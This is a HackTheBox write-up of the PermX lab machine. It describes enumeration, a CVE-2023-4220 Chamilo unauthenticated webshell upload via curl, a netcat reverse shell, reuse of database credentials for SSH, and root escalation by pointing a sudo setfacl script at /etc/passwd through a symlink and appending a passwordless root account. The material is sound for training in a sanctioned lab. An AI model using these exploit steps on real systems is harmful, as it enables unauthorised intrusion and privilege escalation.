# <div align="center">[PermX - HackTheBox writeup](https://app.hackthebox.com/machines/PermX)</div>

<div align="center">I abused an unauthenticated Chamilo file upload to land a www-data shell, reused database creds to SSH in as mtz, then turned a sudo ACL script into a root shell by writing to /etc/passwd through a symlink.</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-banner.png" alt="PermX" width="300" /></p>

## Introduction

PermX is an easy Linux box that runs **Chamilo LMS** on a subdomain. The foothold comes from **CVE-2023-4220**, an unauthenticated file upload in the bigUpload component that lets me drop a PHP webshell and get code execution as www-data. From there I read the **Chamilo configuration.php** file, pulled the database password, and found it was reused for the local user **mtz**, so I logged in over SSH. For root I looked at a **sudo-runnable ACL script** that calls **setfacl**, and because it follows symlinks I pointed it at /etc/passwd and added my own root account.

## Enumeration

I started with a basic nmap scan to see what was exposed.

```
death@esther:~$ nmap -sV -sC 10.10.11.23 
Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-08-26 22:44 IST
Nmap scan report for permx.htb (10.10.11.23)
Host is up (0.13s latency).
Not shown: 997 closed tcp ports (conn-refused)
PORT    STATE    SERVICE           VERSION
22/tcp  open     ssh               OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 e2:5c:5d:8c:47:3e:d8:72:f7:b4:80:03:49:86:6d:ef (ECDSA)
|_  256 1f:41:02:8e:6b:17:18:9c:a0:ac:54:23:e9:71:30:17 (ED25519)
80/tcp  open     http              Apache httpd 2.4.52
|_http-title: eLEARNING
|_http-server-header: Apache/2.4.52 (Ubuntu)
625/tcp filtered apple-xsrvr-admin
Service Info: Host: 127.0.1.1; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 80.93 seconds
```

Only two ports really matter here:

* SSH on port 22
* HTTP on port 80

I added the host to my /etc/hosts so I could browse it by name.

```
echo "10.10.11.23 permx.htb" | sudo tee -a /etc/hosts
```

Browsing to the site gives a generic eLEARNING template. Down at the bottom of the page I noticed some contact details, including an email on the htb.com domain:

* 123 Street, New York, USA
* +012 345 67890
* permx@htb.com

That htb.com email made me think there were likely virtual hosts in play, so I fuzzed for subdomains with ffuf.

```
ffuf -w ~/wordlists/seclists/current/Discovery/DNS/subdomains-top1million-20000.txt -u http://permx.htb/ -H "Host:FUZZ.premx.htb" -c -ms 200 -s
```

```
death@esther:~$ ffuf -w ~/wordlists/seclists/current/Discovery/DNS/subdomains-top1million-20000.txt -u http://permx.htb/ -H "Host:FUZZ.premx.htb" -c -ms 200 -s

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://permx.htb/
 :: Wordlist         : FUZZ: /home/death/wordlists/seclists/current/Discovery/DNS/subdomains-top1million-20000.txt
 :: Header           : Host: FUZZ.premx.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response size: 200
________________________________________________

lms
www
:: Progress: [19966/19966] :: Job [1/1] :: 244 req/sec :: Duration: [0:01:15] :: Errors: 0 ::
```

The interesting one is `lms`, so I added it to my hosts file as well.

```
echo "10.10.11.23 lms.permx.htb" | sudo tee -a /etc/hosts
```

Visiting http://lms.permx.htb/ lands on a Chamilo LMS login page.

## Foothold - Chamilo CVE-2023-4220

With Chamilo running, I looked into known issues and quickly landed on CVE-2023-4220. It is an unauthenticated file upload flaw in the bigUpload component. The upload handler does not sanitise what it accepts, so I can post a PHP file and then browse to it under:

```
/main/inc/lib/javascript/bigupload/files
```

When I opened http://lms.permx.htb/main/inc/lib/javascript/bigupload/files/ in a browser, there were already some leftover shells sitting in that directory from other players, which confirmed the path was writable and the exploit worked.

I wrote my own simple PHP webshell so I had something I controlled. I saved it as `php-shell.php` since `shell.php` already existed. It is a one-liner that takes a command from the request and runs it through the PHP system call.

Then I uploaded it by posting to the bigUpload endpoint with the `post-unsupported` action.

```
curl -F 'bigUploadFile=@php-shell.php' 'http://lms.permx.htb/main/inc/lib/javascript/bigupload/inc/bigUpload.php?action=post-unsupported'
```

Once it was uploaded I could reach it under the files directory and run commands through the `cmd` parameter. To get a proper shell I started a listener in another terminal.

```
nc -lnvp 1234
```

After triggering a bash reverse shell through the webshell, my listener caught the connection as www-data.

```
death@esther:~/Lab/htb-labs/permx$ nc -lnvp 1234
Listening on 0.0.0.0 1234
Connection received on 10.10.11.23 45382
Linux permx 5.15.0-113-generic #123-Ubuntu SMP Mon Jun 10 08:16:17 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux
 18:50:47 up  4:42,  0 users,  load average: 0.00, 0.00, 0.00
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$ 
```

First thing I did was upgrade to a nicer TTY.

```
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

## Lateral movement - credential reuse to mtz

Chamilo stores its database connection details in a config file. I read it to see if there were any usable credentials.

```
cat /var/www/chamilo/app/config/configuration.php
```

```
// Database connection settings.
$_configuration['db_host'] = 'localhost';
$_configuration['db_port'] = '3306';
$_configuration['main_database'] = 'chamilo';
$_configuration['db_user'] = 'chamilo';
$_configuration['db_password'] = '03F6lY3uXAP2bkW8';
// Enable access to database management for platform admins.
$_configuration['db_manager_enabled'] = false;
```

That gave me a password. Before trying it I checked which real users had a login shell.

```
www-data@permx:/$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
...
mtz:x:1000:1000:mtz:/home/mtz:/bin/bash
...
mysql:x:114:120:MySQL Server,,,:/nonexistent:/bin/false
```

The only interesting account is `mtz`. People reuse passwords all the time, so I tried the database password against mtz over SSH.

* User = `mtz`
* Pass = `03F6lY3uXAP2bkW8`

```
death@esther:~/Lab/htb-labs/permx$ ssh mtz@10.10.11.23
The authenticity of host '10.10.11.23 (10.10.11.23)' can't be established.
ED25519 key fingerprint is SHA256:u9/wL+62dkDBqxAG3NyMhz/2FTBJlmVC1Y1bwaNLqGA.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.10.11.23' (ED25519) to the list of known hosts.
mtz@10.10.11.23's password: 
Welcome to Ubuntu 22.04.4 LTS (GNU/Linux 5.15.0-113-generic x86_64)

  System load:           0.0
  Usage of /:            60.1% of 7.19GB
  Memory usage:          26%
  Swap usage:            0%
  Processes:             311
  Users logged in:       0
  IPv4 address for eth0: 10.10.11.23

Last login: Mon Aug 26 16:23:40 2024 from 10.10.14.91
mtz@permx:~$ 
```

The password reuse worked and I had a stable SSH session as mtz. I grabbed the user flag.

```
find / -type f -name user*.txt 2> /dev/null
```

```
mtz@permx:~$ cat /home/mtz/user.txt
de308dd04225c886c8ca6b6a2ff92944
```

## Privilege escalation - sudo ACL script to root

The first thing I always check as a new user is sudo rights.

```
mtz@permx:~$ sudo -l
Matching Defaults entries for mtz on permx:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User mtz may run the following commands on permx:
    (ALL : ALL) NOPASSWD: /opt/acl.sh
```

So mtz can run `/opt/acl.sh` as root with no password. Let me read what it does.

```
mtz@permx:~$ cat /opt/acl.sh 
#!/bin/bash

if [ "$#" -ne 3 ]; then
    /usr/bin/echo "Usage: $0 user perm file"
    exit 1
fi

user="$1"
perm="$2"
target="$3"

if [[ "$target" != /home/mtz/* || "$target" == *..* ]]; then
    /usr/bin/echo "Access denied."
    exit 1
fi

# Check if the path is a file
if [ ! -f "$target" ]; then
    /usr/bin/echo "Target must be a file."
    exit 1
fi

/usr/bin/sudo /usr/bin/setfacl -m u:"$user":"$perm" "$target"
```

The script takes a user, a permission, and a file, then runs setfacl as root to grant that permission. It tries to lock me into /home/mtz and blocks `..`, but there is a hole: the `-f` test and setfacl both follow symlinks. So if I drop a symlink inside /home/mtz that points to a file somewhere else, the path check passes while setfacl actually operates on the real target.

I pointed a symlink at /etc/passwd.

```
ln -s /etc/passwd /home/mtz/test
```

Then I used the script to give myself read and write on it. The path is under /home/mtz so the check is happy, but the ACL lands on /etc/passwd.

```
sudo /opt/acl.sh mtz rw /home/mtz/test
```

Now that I could write to /etc/passwd through the symlink, I added a new root-level account. A blank password field here means no password is required to switch to it.

```
echo "root3::0:0:root3:/root:/bin/bash" >> ./test
```

Then I just switched to that account.

```
su root3
```

That dropped me into a root shell, and I read the root flag.

```
root@permx:/home/mtz# cat /root/root.txt 
2e75395638c246ce3f50b67f55329255
```

That is PermX done: an unauthenticated Chamilo upload for the foothold, reused database credentials for the pivot to mtz, and a symlink against a sudo setfacl script for root.
